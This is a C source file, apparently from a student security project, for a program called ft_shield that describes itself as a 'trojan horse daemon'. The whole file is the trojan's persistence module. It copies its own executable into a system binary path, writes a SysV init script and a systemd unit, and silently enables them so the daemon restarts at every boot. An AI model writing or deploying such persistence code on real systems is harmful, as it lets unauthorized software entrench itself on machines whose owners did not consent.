#include "ft_shield.h"

static const char *init_script_content = 
"#!/bin/sh\n"
"### BEGIN INIT INFO\n"
"# Provides:          ft_shield\n"
"# Required-Start:    $local_fs $network $syslog\n"
"# Required-Stop:     $local_fs $network $syslog\n"
"# Default-Start:     2 3 4 5\n"
"# Default-Stop:      0 1 6\n"
"# Short-Description: ft_shield daemon\n"
"# Description:       ft_shield trojan horse daemon\n"
"### END INIT INFO\n"
"\n"
"NAME=ft_shield\n"
"DAEMON=/bin/ft_shield\n"
"PIDFILE=/var/run/ft_shield.pid\n"
"LOCKFILE=/var/lock/ft_shield.lock\n"
"\n"
"# Ensure required directories exist\n"
"mkdir -p /var/run /var/lock 2>/dev/null\n"
"\n"
"start() {\n"
"    if [ -f $PIDFILE ] && kill -0 $(cat $PIDFILE) 2>/dev/null; then\n"
"        echo \"$NAME is already running.\"\n"
"        return 1\n"
"    fi\n"
"    echo -n \"Starting $NAME: \"\n"
"    \n"
"    # Start daemon - runs as daemon by default\n"
"    PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\n"
"    export PATH\n"
"    $DAEMON >/dev/null 2>&1 &\n"
"    \n"
"    # Wait for daemon to write PID file (daemon does double-fork)\n"
"    count=0\n"
"    while [ $count -lt 50 ]; do\n"
"        if [ -f $PIDFILE ] && kill -0 $(cat $PIDFILE) 2>/dev/null; then\n"
"            echo \"OK\"\n"
"            return 0\n"
"        fi\n"
"        sleep 0.1\n"
"        count=$((count + 1))\n"
"    done\n"
"    \n"
"    echo \"FAIL\"\n"
"    return 1\n"
"}\n"
"\n"
"stop() {\n"
"    if [ ! -f $PIDFILE ] || ! kill -0 $(cat $PIDFILE) 2>/dev/null; then\n"
"        echo \"$NAME is not running.\"\n"
"        return 1\n"
"    fi\n"
"    echo -n \"Stopping $NAME: \"\n"
"    kill $(cat $PIDFILE) 2>/dev/null\n"
"    sleep 1\n"
"    if kill -0 $(cat $PIDFILE) 2>/dev/null; then\n"
"        kill -9 $(cat $PIDFILE) 2>/dev/null\n"
"    fi\n"
"    rm -f $PIDFILE $LOCKFILE\n"
"    echo \"OK\"\n"
"    return 0\n"
"}\n"
"\n"
"status() {\n"
"    if [ -f $PIDFILE ] && kill -0 $(cat $PIDFILE) 2>/dev/null; then\n"
"        echo \"$NAME is running with PID $(cat $PIDFILE).\"\n"
"        return 0\n"
"    else\n"
"        echo \"$NAME is not running.\"\n"
"        return 1\n"
"    fi\n"
"}\n"
"\n"
"case \"$1\" in\n"
"    start)\n"
"        start\n"
"        ;;\n"
"    stop)\n"
"        stop\n"
"        ;;\n"
"    restart)\n"
"        stop\n"
"        start\n"
"        ;;\n"
"    status)\n"
"        status\n"
"        ;;\n"
"    *)\n"
"    echo \"Usage: $0 {start|stop|restart|status}\"\n"
"    exit 1\n"
"    ;;\n"
"esac\n"
"\n"
"exit 0\n";

static const char *systemd_unit_content =
"[Unit]\n"
"Description=ft_shield trojan horse daemon\n"
"After=network.target\n"
"\n"
"[Service]\n"
"Type=forking\n"
"ExecStart=/bin/ft_shield\n"
"PIDFile=/var/run/ft_shield.pid\n"
"ExecStop=/bin/sh -c '/bin/kill $MAINPID 2>/dev/null || true'\n"
"\n"
"[Install]\n"
"WantedBy=multi-user.target\n";

static int enable_service(void)
{
    int ret = -1;
    
    if (access("/bin/systemctl", X_OK) == 0 || access("/usr/bin/systemctl", X_OK) == 0) {
        ret = system("systemctl enable ft_shield >/dev/null 2>&1");
        if (ret == 0) {
            return (0);
        }
    }
    if (access("/usr/sbin/update-rc.d", X_OK) == 0) {
        ret = system("update-rc.d ft_shield defaults >/dev/null 2>&1");
        if (ret == 0) {
            return (0);
        }
    }
    return (-1);
}

/* Public wrapper: enables the ft_shield service to start automatically on boot. */
int ensure_service_auto_start(void)
{
    return (enable_service());
}

int install_init_script(void)
{
    FILE *f = fopen(INIT_SCRIPT_PATH, "w");
    if (!f) {
        return (-1);
    }

    fwrite(init_script_content, 1, strlen(init_script_content), f);
    fclose(f);

    chmod(INIT_SCRIPT_PATH, 0755);

    /* Install systemd unit file if systemd is available */
    if (access("/bin/systemctl", X_OK) == 0 || access("/usr/bin/systemctl", X_OK) == 0) {
        FILE *sf = fopen("/etc/systemd/system/ft_shield.service", "w");
        if (sf) {
            fwrite(systemd_unit_content, 1, strlen(systemd_unit_content), sf);
            fclose(sf);
            chmod("/etc/systemd/system/ft_shield.service", 0644);
            system("systemctl daemon-reload >/dev/null 2>&1");
        }
    }

    enable_service();

    return (0);
}

int uninstall_init_script(void)
{
    unlink(INIT_SCRIPT_PATH);
    unlink("/etc/systemd/system/ft_shield.service");
    return (0);
}

int install_binary(void)
{
    char current_path[4096];
    ssize_t len = readlink("/proc/self/exe", current_path, sizeof(current_path) - 1);
    if (len <= 0) {
        return (-1);
    }
    current_path[len] = '\0';

    if (strcmp(current_path, BINARY_PATH) == 0) {
        return (0);
    }

    FILE *src = fopen(current_path, "rb");
    if (!src) {
        return (-1);
    }

    FILE *dst = fopen(BINARY_PATH, "wb");
    if (!dst) {
        fclose(src);
        return (-1);
    }

    char buf[4096];
    size_t n;
    while ((n = fread(buf, 1, sizeof(buf), src)) > 0) {
        fwrite(buf, 1, n, dst);
    }

    fclose(src);
    fclose(dst);

    chmod(BINARY_PATH, 0755);

    return (0);
}